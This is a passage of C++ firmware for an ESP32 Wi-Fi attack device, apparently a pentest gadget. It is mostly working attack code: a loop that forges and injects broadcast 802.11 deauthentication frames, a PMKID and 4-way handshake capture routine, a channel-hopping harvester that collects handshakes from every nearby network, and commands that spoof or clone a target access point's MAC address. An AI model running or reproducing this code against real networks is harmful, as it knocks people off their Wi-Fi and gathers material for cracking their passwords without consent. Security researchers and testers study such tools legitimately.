      unsigned long now = millis();
      if (now - lastBurst >= 5000) {
        lastBurst = now;
        for (int b = 0; b < 5; b++) {
          deauth[0] = 0xC0; deauth[1] = 0x00; deauth[2] = 0x00; deauth[3] = 0x00;
          memcpy(deauth + 4, bcast, 6); memcpy(deauth + 10, bssid, 6); memcpy(deauth + 16, bssid, 6);
          deauth[22] = (uint8_t)((seq << 4) & 0xFF); deauth[23] = (uint8_t)((seq >> 4) & 0xFF); seq++;
          deauth[24] = 0x07; deauth[25] = 0x00;
          esp_wifi_80211_tx(WIFI_IF_STA, deauth, 26, false);
          delay(2);
        }
      }
      delay(20);
    }
#else
    (void)bssid;
    Serial.println("PMKID:LISTENING reconnect a client to this AP now (toggle its WiFi)");
    unsigned long start = millis();
    while (millis() - start < (unsigned long)seconds * 1000UL) {
      if (pmkidFound) break;
      promiscRingDrain(out);
      delay(20);
    }
#endif
    stopPromiscuous();
    promiscRingDrain(out);
    g_pSinkToRing = false;
    Serial.println(pmkidFound ? "PMKIDDONE:OK" : "PMKIDDONE:NONE");
  }
#undef Serial
#pragma pop_macro("Serial")
}

// Channel-hopping passive PMKID/handshake harvester (#5). Unlike WIFIPMKID (which locks
// to one selected AP) this cycles channels 1-13 opportunistically collecting every M1/PMKID
// and assembled 4-way handshake the band offers while it runs - a background collector.
// Passive only: never transmits, so it isn't gated behind SETTINGS:ATTACKS.
void runHarvest(Print& out, int seconds) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  pmkidFound = false;
  Serial.println("HARVEST:LISTENING hopping channels 1-13 for PMKIDs + handshakes");
  g_pSinkToRing = (&out != g_physSerial);
  startPromiscuous(PromiscMode::SNIFF_PMKID);
  static const uint8_t chans[] = {1,2,3,4,5,6,7,8,9,10,11,12,13};
  const int nch = (int)(sizeof(chans) / sizeof(chans[0]));
  int ci = 0;
  const unsigned long dwellMs = 350;
  unsigned long start = millis();
  unsigned long lastHop = 0;
  while (millis() - start < (unsigned long)seconds * 1000UL) {
    unsigned long now = millis();
    if (now - lastHop >= dwellMs) {
      lastHop = now;
      esp_wifi_set_channel(chans[ci], WIFI_SECOND_CHAN_NONE);
      ci = (ci + 1) % nch;
    }
    promiscRingDrain(out);
    delay(10);
  }
  stopPromiscuous();
  promiscRingDrain(out);
  g_pSinkToRing = false;
  Serial.println("HARVESTDONE");
#undef Serial
#pragma pop_macro("Serial")
}

bool handleCommand(const String& line, Print& out) {
#pragma push_macro("Serial")
#undef Serial
#define Serial out
  if (line == "WIFISCANAP") { scanAp(out); return true; }
  if (line == "WIFISCANSTA") { scanSta(out); return true; }
  if (line == "WIFISCANALL") { scanAp(out); scanSta(out); return true; }
  if (line == "WIFIWARDRIVE") { runWardrive(out); return true; }

  if (line == "WIFILIST:AP") {
    for (int i = 0; i < apCount; i++) printApEntry(i, out);
    Serial.println("DONE"); return true;
  }
  if (line == "WIFILIST:STA") {
    for (int i = 0; i < staCount; i++) printStaEntry(i, out);
    Serial.println("DONE"); return true;
  }

  if (line.startsWith("WIFISELECT:AP:")) {
    int idx = line.substring(14).toInt();
    if (idx < 0 || idx >= apCount) Serial.println("ERROR");
    else { selectedApIndex = idx; Serial.println("OK"); }
    return true;
  }
  if (line.startsWith("WIFISELECT:STA:")) {
    int idx = line.substring(15).toInt();
    if (idx < 0 || idx >= staCount) Serial.println("ERROR");
    else { selectedStaIndex = idx; Serial.println("OK"); }
    return true;
  }
  if (line.startsWith("WIFIAPINFO:")) {
    int idx = line.substring(11).toInt();
    if (idx < 0 || idx >= apCount) Serial.println("ERROR");
    else printApEntry(idx, out);
    return true;
  }

  if (line == "WIFICHANNEL") {
    uint8_t channel; wifi_second_chan_t second;
    esp_wifi_get_channel(&channel, &second);
    Serial.print("CHANNEL:"); Serial.println(channel);
    return true;
  }
  if (line.startsWith("WIFICHANNEL:")) {
    int ch = line.substring(12).toInt();
    if (ch < 1 || ch > 14) Serial.println("ERROR");
    else Serial.println(esp_wifi_set_channel((uint8_t)ch, WIFI_SECOND_CHAN_NONE) == ESP_OK ? "OK" : "ERROR");
    return true;
  }

  if (line == "WIFIPACKETCOUNT") {
    promiscCounter = 0;
    startPromiscuous(PromiscMode::PACKETCOUNT);
    unsigned long start = millis();
    while (millis() - start < (unsigned long)WIFI_PACKETCOUNT_SECONDS * 1000UL) delay(10);
    stopPromiscuous();
    Serial.print("COUNT:"); Serial.println(promiscCounter);
    return true;
  }

  if (line == "WIFISIGMON") {
    uint8_t bssid[6]; uint8_t channel; String ssid;
    if (!getSelectedAp(bssid, &channel, &ssid)) { Serial.println("ERROR"); return true; }
    memcpy(sigmonTargetBssid, bssid, 6);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    startPromiscuous(PromiscMode::SIGMON);
    unsigned long start = millis();
    while (millis() - start < (unsigned long)WIFI_SIGMON_SECONDS * 1000UL) delay(10);
    stopPromiscuous();
    Serial.println("DONE");
    return true;
  }

  if (line == "WIFIPCAP") { runPcapCapture(out); return true; }

  if (line.startsWith("WIFISNIFF:")) {
    String rest = line.substring(10); rest.trim();
    int secs = WIFI_SNIFF_SECONDS;
    int sep = rest.indexOf(':');
    String mode = rest;
    if (sep >= 0) {
      mode = rest.substring(0, sep);
      long v = rest.substring(sep + 1).toInt();
      if (v > 0 && v <= 300) secs = (int)v;
    }
    mode.trim(); mode.toUpperCase();
    if (!runSniff(mode, secs, out)) Serial.println("ERROR:BADMODE");
    return true;
  }

  if (line == "WIFIMAC:GET") {
    uint8_t mac[6]; esp_wifi_get_mac(WIFI_IF_STA, mac);
    Serial.print("MAC:"); Serial.println(macToString(mac));
    return true;
  }
  if (line == "WIFIMAC:RAND") {
    captureFactoryMacIfNeeded();
    uint8_t mac[6]; randomLocalMac(mac);
    esp_err_t err = esp_wifi_set_mac(WIFI_IF_STA, mac);
    if (err == ESP_OK) { Serial.print("MAC:"); Serial.println(macToString(mac)); }
    else Serial.println("ERROR");
    return true;
  }
  if (line.startsWith("WIFIMAC:CLONE:")) {
    captureFactoryMacIfNeeded();
    uint8_t mac[6];
    if (!macFromString(line.substring(14), mac)) { Serial.println("ERROR:BADMAC"); return true; }
    Serial.println(esp_wifi_set_mac(WIFI_IF_STA, mac) == ESP_OK ? "OK" : "ERROR");
    return true;
  }
  if (line == "WIFIMAC:CLONEAP") {
    uint8_t bssid[6]; uint8_t channel; String ssid;
    if (!getSelectedAp(bssid, &channel, &ssid)) { Serial.println("ERROR:NOAPSELECTED"); return true; }
    captureFactoryMacIfNeeded();
    Serial.println(esp_wifi_set_mac(WIFI_IF_STA, bssid) == ESP_OK ? "OK" : "ERROR");
    return true;
  }
  if (line == "WIFIMAC:RESET") {
    if (!factoryMacCaptured) { Serial.println("ERROR:NOFACTORYMAC"); return true; }
    esp_err_t err = esp_wifi_set_mac(WIFI_IF_STA, factoryStaMac);
    Serial.println(err == ESP_OK ? "OK" : "ERROR");
    return true;
  }

  if (line == "WIFIPINGSCAN") { runPingScan(out); return true; }
  if (line == "WIFIARPSCAN") { runArpScan(out); return true; }
  if (line == "WIFIMACTRACK") { runMacTrack(out); return true; }
  if (line == "WIFIPMKID" || line.startsWith("WIFIPMKID:")) {
#ifdef FOX_ENABLE_RAW_TX
    // WIFIPMKID injects broadcast deauths in raw-TX builds, so honour the attacks toggle
    // like WIFIATTACK:* does. The default (passive) build never transmits, so it isn't gated.
    if (!FoxSettings::attacksEnabled()) { Serial.println("ERROR:DISABLED"); return true; }
#endif
    int secs = WIFI_PMKID_SECONDS;
    int sep = line.indexOf(':');
    if (sep >= 0) {
      long v = line.substring(sep + 1).toInt();
      if (v > 0 && v <= 300) secs = (int)v;
    }
    runPmkid(out, secs);
    return true;
  }

  if (line == "WIFIHARVEST" || line.startsWith("WIFIHARVEST:")) {
    int secs = 60;
    int sep = line.indexOf(':');
    if (sep >= 0) {
      long v = line.substring(sep + 1).toInt();
      if (v > 0 && v <= 300) secs = (int)v;
    }
    runHarvest(out, secs);
    return true;
  }

  return false;
#undef Serial
#pragma pop_macro("Serial")
}
}
